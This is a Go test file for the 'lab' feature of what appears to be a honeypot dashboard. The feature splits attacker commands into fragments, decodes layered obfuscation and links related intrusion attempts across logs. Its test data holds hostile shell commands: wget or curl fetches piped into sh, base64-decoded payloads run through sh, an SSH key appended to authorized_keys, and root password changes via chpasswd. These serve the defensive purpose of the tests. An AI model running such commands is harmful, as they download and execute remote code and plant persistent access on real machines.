package main

import (
	"compress/gzip"
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"syscall"
	"testing"
)

func labFragsOf(line string) (frags []string, whole string) {
	for _, p := range labSplit(line) {
		whole += p.T
		if p.Frag {
			frags = append(frags, p.T)
		}
	}
	return
}

func TestLabSplit(t *testing.T) {
	key := "AAAAB3NzaC1yc2EAAAADAQABAAABgQC7+x/Zk0" + strings.Repeat("Q9", 20)
	for line, want := range map[string][]string{
		"wget -q http://203.0.113.5/c4d91a/x.sh":       {"wget", "http", "203.0.113.5", "c4d91a", "x.sh"},
		"echo ssh-rsa " + key + " a@b":                 {"echo", "ssh-rsa", key},
		`echo "root:Summ…"|chpasswd`:                   {"echo", "root", "chpasswd"},
		"echo <PASSWORD> | passwd":                     {"echo", "passwd"},
		"cd /usr/local/share/something/else/there/and": {"usr", "local", "share", "something", "else", "there", "and"},
		"caf\xff c4d91a é…":                            {"caf", "c4d91a"},
		"":                                             nil,
	} {
		if got, whole := labFragsOf(line); !slices.Equal(got, want) || whole != line {
			t.Errorf("%q:\n got %q\nwant %q\nwhole %q", line, got, want, whole)
		}
	}
}

func TestLabCommon(t *testing.T) {
	for _, s := range []string{"alpine", "chpasswd", "x86_64", "HISTFILE", "privileged", "postgres", "base64", "authorized_keys", "WGET", "a1b2", "20221208", "1.35.0", "127.0.0.1", "192.168.1.1", "--max-time"} {
		if !labCommon(s) {
			t.Errorf("%s proves nothing", s)
		}
	}
	for _, s := range []string{"c4d91a", "203.0.113.5", "files.example.net", "p2s_loader"} {
		if labCommon(s) {
			t.Errorf("%s could prove something", s)
		}
	}
}

func TestLabPieceOf(t *testing.T) {
	b, f := labCoded(t, labPlain)
	has := func() bool {
		return slices.ContainsFunc(b.labPieceOf(f.ID).Lines, func(l labPieceLine) bool {
			return len(l.Chain) == 2 && slices.Contains(l.Parts, labPart{"c4d91a", true})
		})
	}
	if has() {
		t.Error("shown before it was decoded")
	}
	b.labDecode(f.ID, 1, []string{"base64", "gzip"}, false)
	if p := b.labPieceOf(f.ID); !has() || p.Strain || p.Name != f.Title || !slices.Equal(p.IPs, []string{"198.51.100.24"}) || !slices.Equal(p.Traps, []string{"redis"}) {
		t.Errorf("%+v", p)
	}
	if b.labPieceOf("nope") != nil {
		t.Error("a piece out of nothing")
	}
}

func labLureLine(ip, trap, action, detail string) string {
	return fmt.Sprintf(`{"t":"2026-12-20T10:00:00Z","trap":%q,"ip":%q,"action":%q,"detail":%q}`+"\n", trap, ip, action, detail)
}

func TestLabWhoUses(t *testing.T) {
	dir := t.TempDir()
	shell, lures := filepath.Join(dir, "shell.log"), filepath.Join(dir, "lures.log")
	use := "wget http://203.0.113.5/c4d91a/x.sh"
	os.WriteFile(shell, []byte(labShellLine(labT0, "198.51.100.1", use)+labShellLine(labT0, "198.51.100.1", use)+
		labShellLine(labT0, "198.51.100.2", "wget http://203.0.113.5/c4d91abc/x.sh")+labShellLine(labT0, "198.51.100.3", "uname -a")), 0o640)
	old, _ := os.Create(shell + ".2.gz")
	z := gzip.NewWriter(old)
	z.Write([]byte(labShellLine(labT0, "198.51.100.4", use)))
	z.Close()
	old.Close()
	os.WriteFile(lures, []byte(labLureLine("198.51.100.5", "redis", "payload", "echo "+b64(gz(use))+" | sh")+labLureLine("198.51.100.6", "docker", "create", "alpine | "+use+" | mounts /")), 0o640)
	others, checked := labWhoUses(context.Background(), shell, lures, "c4d91a", nil, func(ip string) bool { return ip == "198.51.100.6" })
	if others != 3 || checked != 5 {
		t.Errorf("%d others of %d, want 3 of 5", others, checked)
	}
	if o, c := labWhoUses(context.Background(), filepath.Join(dir, "none"), "", "c4d91a", nil, func(string) bool { return false }); o != 0 || c != 0 {
		t.Errorf("without logs: %d of %d", o, c)
	}
}

// labBoard is a brain with bare finds a, b, c… holding these scripts, and a log
// with n other attackers, the first use of whom run extra.
func labBoard(t *testing.T, n, use int, extra string, scripts ...string) *brain {
	t.Helper()
	dir, log := t.TempDir(), ""
	for i := range n {
		cmd := "uname -a"
		if i < use {
			cmd = extra
		}
		log += labShellLine(labT0, fmt.Sprintf("203.0.113.%d", 100+i), cmd)
	}
	path := filepath.Join(dir, "shell.log")
	os.WriteFile(path, []byte(log), 0o640)
	b := newBrain(config{DataDir: dir, BeelzebubLog: path})
	for i, s := range scripts {
		id := string(rune('a' + i))
		b.lab.Finds = append(b.lab.Finds, &labFind{ID: id, Kind: "new", Trap: []string{"ssh", "redis", "docker"}[i%3], IP: fmt.Sprintf("198.51.100.%d", i+1),
			T: "2026-12-20T10:00:00Z", Title: s, Steps: []string{s}, Shapes: []string{labNorm(s) + id}})
	}
	return b
}

func labAsk(t *testing.T, b *brain, a, c, frag string) labAnswer {
	t.Helper()
	r, err := b.labTrace(context.Background(), a, c, frag)
	if err != nil {
		t.Fatalf("%s-%s %q: %v", a, c, frag, err)
	}
	return r
}

func TestLabTraceAnswers(t *testing.T) {
	x := "curl http://203.0.113.5/c4d91a/x zz9999 alpine"
	y := "wget http://203.0.113.5/c4d91a/y alpine"
	for _, c := range []struct {
		use  int
		frag string
		want labAnswer
	}{
		{0, "c4d91a", labAnswer{Kind: "holds", Checked: 100, XP: 30}},
		{1, "c4d91a", labAnswer{Kind: "weak", Others: 1, Checked: 100}},
		{2, "c4d91a", labAnswer{Kind: "many", Others: 2, Checked: 100}},
		{0, "alpine", labAnswer{Kind: "common"}},
		{0, "zz9999", labAnswer{Kind: "one-side"}},
		{0, "nowhere", labAnswer{Kind: "one-side"}},
	} {
		b := labBoard(t, 100, c.use, x, x, y)
		if got := labAsk(t, b, "a", "b", c.frag); got != c.want {
			t.Errorf("%d others, %s: %+v, want %+v", c.use, c.frag, got, c.want)
		}
		if linked := len(b.lab.Links) == 1; linked != (c.want.Kind == "holds") {
			t.Errorf("%s: %+v", c.frag, b.lab.Links)
		}
	}
	b := labBoard(t, 0, 0, "", x, y)
	if _, err := b.labTrace(context.Background(), "a", "b", "c4d91a"); !errors.Is(err, errLabInput) || len(b.lab.Links) != 0 {
		t.Errorf("without logs nothing can hold: %v", err)
	}
	if _, err := b.labTrace(context.Background(), "a", "a", "c4d91a"); !errors.Is(err, errLabInput) {
		t.Errorf("a piece with itself: %v", err)
	}
	if _, err := b.labTrace(context.Background(), "a", "gone", "c4d91a"); !errors.Is(err, errLabGone) {
		t.Errorf("a closed piece: %v", err)
	}
}

func TestLabTraceXP(t *testing.T) {
	x, y := "curl c4d91a alpine", "wget c4d91a alpine"
	b := labBoard(t, 100, 0, "", x, y)
	labAsk(t, b, "a", "b", "alpine")
	if r := labAsk(t, b, "b", "a", "c4d91a"); r.XP != 10 || b.lab.XP != 10 || b.game().TodaySrc["lab"] != 10 {
		t.Errorf("at the second try: %+v, lab %d", r, b.lab.XP)
	}
	if r := labAsk(t, b, "a", "b", "c4d91a"); r.Kind != "holds" || r.XP != 0 || len(b.lab.Links) != 1 || b.lab.XP != 10 {
		t.Errorf("again: %+v, %+v", r, b.lab.Links)
	}
	if b.game().Unlocked["lab_first_link"] == "" || b.game().Unlocked["lab_cross_link"] == "" {
		t.Error("achievements")
	}
	b.labSave()
	again := newBrain(b.cfg)
	if len(again.lab.Links) != 1 || again.lab.Links[0].Frag != "c4d91a" {
		t.Errorf("after a restart: %+v", again.lab.Links)
	}
}

// A lab.json of v1.26.0 knows nothing of links: writing to it must not panic.
func TestLabReadsAnOldFile(t *testing.T) {
	b := labBoard(t, 100, 0, "", "curl c4d91a", "wget c4d91a")
	raw := `{"finds":[{"id":"a","kind":"new","trap":"ssh","ip":"198.51.100.1","t":"2026-12-20T10:00:00Z","title":"x","why":"","steps":["curl c4d91a"],"others":0,"shapes":["x"]},
	{"id":"b","kind":"new","trap":"ssh","ip":"198.51.100.2","t":"2026-12-20T10:00:00Z","title":"y","why":"","steps":["wget c4d91a"],"others":0,"shapes":["y"]}],"strains":null,"known":{"ssh":["x"]},"dropped":{},"days":{},"xp":40}`
	os.WriteFile(b.labFile(), []byte(raw), 0o640)
	old := newBrain(b.cfg)
	if old.labBroken || len(old.lab.Finds) != 2 || old.lab.XP != 40 {
		t.Fatalf("%+v", old.lab)
	}
	labAsk(t, old, "a", "b", "curl")
	if r := labAsk(t, old, "a", "b", "c4d91a"); r.XP != 10 {
		t.Errorf("%+v", r)
	}
	if err := old.labNameGroup("a", "Night Kiln"); err != nil {
		t.Error(err)
	}
}

func TestLabTraceTied(t *testing.T) {
	b := labBoard(t, 100, 0, "", "curl c4d91a", "wget c4d91a", "tftp c4d91a")
	b.lab.Finds[1].IP = b.lab.Finds[0].IP
	if r := labAsk(t, b, "a", "b", "c4d91a"); r != (labAnswer{Kind: "tied"}) || len(b.lab.Links) != 0 || len(b.lab.Tries) != 0 {
		t.Errorf("same address: %+v %+v", r, b.lab)
	}
	st, _, _ := b.labVerdict("a", "new", []string{"other"}, "Paper Lantern", "", "")
	b.lab.Finds[1].Near = st.ID
	if r := labAsk(t, b, "c", st.ID, "c4d91a"); r.Kind != "tied" {
		t.Errorf("a variant and its strain: %+v", r)
	}
	if ties := b.labTies(); len(ties) != 2 {
		t.Errorf("%v", ties)
	}
}

func TestLabTraceFollowsTheVerdict(t *testing.T) {
	c := " c4d91a"
	b := labBoard(t, 100, 0, "", "one"+c, "two"+c, "three"+c, "four"+c)
	for _, p := range []string{"ab", "bc", "ac", "cd"} {
		labAsk(t, b, p[:1], p[1:], "c4d91a")
	}
	b.labNameGroup("a", "Night Kiln")
	st, _, err := b.labVerdict("a", "new", []string{"other"}, "Paper Lantern", "", "")
	if err != nil || len(b.lab.Links) != 4 || b.lab.Links[0].A != st.ID || b.lab.Names[st.ID] != "Night Kiln" || b.lab.Names["a"] != "" {
		t.Fatalf("named: %+v %v %v", b.lab.Links, b.lab.Names, err)
	}
	// b becomes a variant of the strain it is linked to: that link goes, and b-c is now a second strain-c
	b.lab.Finds[0].Near = st.ID
	if _, _, err := b.labVerdict("b", "variant", []string{"other"}, "", "", ""); err != nil || len(b.lab.Links) != 2 {
		t.Fatalf("variant: %+v %v", b.lab.Links, err)
	}
	if _, _, err := b.labVerdict("c", "noise", nil, "", "", ""); err != nil || len(b.lab.Links) != 0 || len(b.lab.Names) != 0 {
		t.Fatalf("noise: %+v %v %v", b.lab.Links, b.lab.Names, err)
	}
}

func TestLabTraceGroups(t *testing.T) {
	b := labBoard(t, 100, 0, "", "one c4d91a", "two c4d91a", "three c4d91a", "four c4d91a")
	labAsk(t, b, "a", "b", "c4d91a")
	labAsk(t, b, "c", "d", "c4d91a")
	if err := b.labNameGroup("d", "Second"); err != nil {
		t.Fatal(err)
	}
	b.labNameGroup("b", " First  one ")
	if g := b.labGroups(); len(g) != 2 || g[0].Name != "First one" || g[1].Name != "Second" {
		t.Fatalf("%+v", g)
	}
	labAsk(t, b, "d", "a", "c4d91a")
	if g := b.labGroups(); len(g) != 1 || g[0].Name != "First one" || len(g[0].Pieces) != 4 {
		t.Fatalf("%+v", g)
	}
	if err := b.labNameGroup("a", strings.Repeat("x", 61)); !errors.Is(err, errLabInput) {
		t.Errorf("a long name: %v", err)
	}
	if err := b.labNameGroup("nope", "x"); !errors.Is(err, errLabGone) {
		t.Errorf("a piece without links: %v", err)
	}
	if b.labNameGroup("c", ""); b.labGroups()[0].Name != "" {
		t.Error("an empty name clears it")
	}
}

// The logs are read without b.mu: the dashboard keeps answering, and what
// changed in the meantime counts.
func TestLabTraceDoesNotBlock(t *testing.T) {
	b := labBoard(t, 0, 0, "", "curl c4d91a", "wget c4d91a")
	os.Remove(b.cfg.BeelzebubLog)
	if err := syscall.Mkfifo(b.cfg.BeelzebubLog, 0o600); err != nil {
		t.Skip(err)
	}
	done := make(chan error)
	go func() {
		_, err := b.labTrace(context.Background(), "a", "b", "c4d91a")
		done <- err
	}()
	w, err := os.OpenFile(b.cfg.BeelzebubLog, os.O_WRONLY, 0) // waits for the reader
	if err != nil {
		t.Fatal(err)
	}
	b.mu.Lock()
	b.labVerdict("a", "noise", nil, "", "", "")
	b.mu.Unlock()
	w.WriteString(labShellLine(labT0, "203.0.113.9", "uname -a"))
	w.Close()
	if err := <-done; !errors.Is(err, errLabGone) || b.lab.XP != 0 || len(b.lab.Links) != 0 {
		t.Errorf("%v, %+v", err, b.lab.Links)
	}
}

// Whatever the operator can open by hand, the count must open in the logs too:
// or a fragment everybody uses would look unique.
func TestLabTraceOpensWhatTheOperatorOpened(t *testing.T) {
	script := "curl http://203.0.113.5/c4d91a/x | sh"
	xor := []byte(script)
	for i := range xor {
		xor[i] ^= 77
	}
	four := script
	for range 4 {
		four = b64(four)
	}
	esc := ""
	for _, c := range []byte(script) {
		esc += fmt.Sprintf("%%%02x", c)
	}
	for name, c := range map[string]struct {
		cmd   string
		step  int
		chain []string
	}{
		"after a longer key": {`echo "ssh-rsa ` + strings.Repeat("QUJDQ1Vx", 30) + ` a" >> .ssh/authorized_keys; echo ` + b64(script) + ` | base64 -d | sh`, 1, []string{"base64"}},
		"the shorter of two": {"echo " + b64(strings.Repeat("sleep 100; ", 20)) + " | base64 -d | sh; echo " + b64(script) + " | base64 -d | sh", 1, []string{"base64"}},
		"url":                {"python3 -c " + esc, 0, []string{"url"}},
		"xor":                {"echo " + b64(string(xor)) + " | base64 -d | ./x", 0, []string{"base64", "xor:77"}},
		"four layers":        {"echo " + four + " | ./x", 0, []string{"base64", "base64", "base64", "base64"}},
	} {
		b := labBoard(t, 100, 60, c.cmd, "x", "y")
		for i, f := range b.lab.Finds {
			f.Steps = labSteps(c.cmd)
			if _, err := b.labDecode(f.ID, c.step, c.chain, false); err != nil {
				t.Fatalf("%s %d: %v", name, i, err)
			}
		}
		if r := labAsk(t, b, "a", "b", "c4d91a"); r.Kind != "many" || r.Others != 60 {
			t.Errorf("%s: %+v, want 60 others", name, r)
		}
	}
}

func TestLabTraceIgnoresOurselves(t *testing.T) {
	b := labBoard(t, 100, 1, "curl c4d91a", "curl c4d91a", "wget c4d91a")
	b.allowIPs = map[string]bool{"203.0.113.100": true}
	if r := labAsk(t, b, "a", "b", "c4d91a"); r.Kind != "holds" || r.Checked != 99 {
		t.Errorf("the operator is no attacker: %+v", r)
	}
	for _, w := range []string{"exploit", "upload", "heist", "payload"} {
		if !labCommon(w) {
			t.Errorf("%s is our own word", w)
		}
	}
}

func TestLabTraceStopsWithTheRequest(t *testing.T) {
	b := labBoard(t, 100, 0, "", "curl c4d91a", "wget c4d91a")
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := b.labTrace(ctx, "a", "b", "c4d91a"); err == nil || len(b.lab.Links) != 0 || b.lab.XP != 0 {
		t.Errorf("%v %+v", err, b.lab.Links)
	}
}
